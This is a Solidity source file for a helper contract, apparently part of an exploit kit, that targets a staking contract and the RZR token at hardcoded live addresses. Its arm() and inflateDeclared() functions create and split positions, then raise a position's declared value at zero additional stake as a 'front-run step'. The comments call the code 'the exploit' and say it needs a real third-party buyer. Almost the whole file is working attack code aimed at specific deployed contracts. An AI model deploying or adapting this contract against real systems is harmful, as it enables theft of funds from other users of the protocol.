// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

interface IERC20R {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

interface IAppStakingR {
    struct Position {
        uint256 amount;
        uint256 declaredValue;
        uint256 rewardPerTokenPaid;
        uint256 rewards;
        uint256 withdrawCooldownEnd;
        uint256 withdrawCooldownStart;
        uint256 buyCooldownEnd;
        uint256 taxPerSecond;
        uint256 taxCredit;
        uint256 lastTaxCollectionTime;
    }
    function createPosition(address to, uint256 amount, uint256 declaredValue, uint256 minLockDuration)
        external returns (uint256 tokenId, uint256 taxPaid);
    function splitPosition(uint256 tokenId, uint256 splitRatio, address to) external returns (uint256 newTokenId);
    function increaseAmount(uint256 tokenId, uint256 additionalAmount, uint256 addtionalDeclaredValue)
        external returns (uint256 depositFee);
    function positions(uint256 tokenId) external view returns (Position memory);
    function ownerOf(uint256 tokenId) external view returns (address);
    function totalStaked() external view returns (uint256);
    function lastId() external view returns (uint256);
}

/// @notice Optional on-chain helper (not required; the exploit can be executed
///         directly from an EOA with the sequence in script/RezerveFrontRun.s.sol).
///         WARNING: requires a real third-party buyer; see README.md.
contract RezerveFrontRunExecutor {
    address public constant RZR = 0xb4444468e444f89e1c2CAc2F1D3ee7e336cBD1f5;
    address public constant APP_STAKING = 0xcD43c9c6ECCA33a0C3EF6E509f7559c5C5e46399;

    /// @notice Arm a new position: create, split off splitRatio, restore declared value at zero extra stake.
    function arm(uint256 amount, uint256 declaredValue, uint256 splitRatio)
        external
        returns (uint256 tokenId, uint256 newTokenId, uint256 smallAmount, uint256 smallDeclared, uint256 keptAmount)
    {
        require(amount > 0 && declaredValue > 0 && splitRatio > 0 && splitRatio < 1e18, "bad params");
        IERC20R(RZR).approve(APP_STAKING, type(uint256).max);
        (tokenId,) = IAppStakingR(APP_STAKING).createPosition(msg.sender, amount, declaredValue, 0);
        newTokenId = IAppStakingR(APP_STAKING).splitPosition(tokenId, splitRatio, msg.sender);
        IAppStakingR.Position memory smallPos = IAppStakingR(APP_STAKING).positions(tokenId);
        IAppStakingR.Position memory keptPos = IAppStakingR(APP_STAKING).positions(newTokenId);
        require(declaredValue > smallPos.declaredValue, "nothing to restore");
        IAppStakingR(APP_STAKING).increaseAmount(tokenId, 0, declaredValue - smallPos.declaredValue);
        smallAmount = smallPos.amount;
        smallDeclared = declaredValue;
        keptAmount = keptPos.amount;
    }

    /// @notice Raise an owned position's declaredValue at zero additional stake (front-run step).
    function inflateDeclared(uint256 tokenId, uint256 targetDeclaredValue) external {
        require(IAppStakingR(APP_STAKING).ownerOf(tokenId) == msg.sender, "not owner");
        IAppStakingR.Position memory p = IAppStakingR(APP_STAKING).positions(tokenId);
        require(p.withdrawCooldownEnd == 0, "in cooldown");
        require(targetDeclaredValue > p.declaredValue, "target<=current");
        IAppStakingR(APP_STAKING).increaseAmount(tokenId, 0, targetDeclaredValue - p.declaredValue);
    }
}
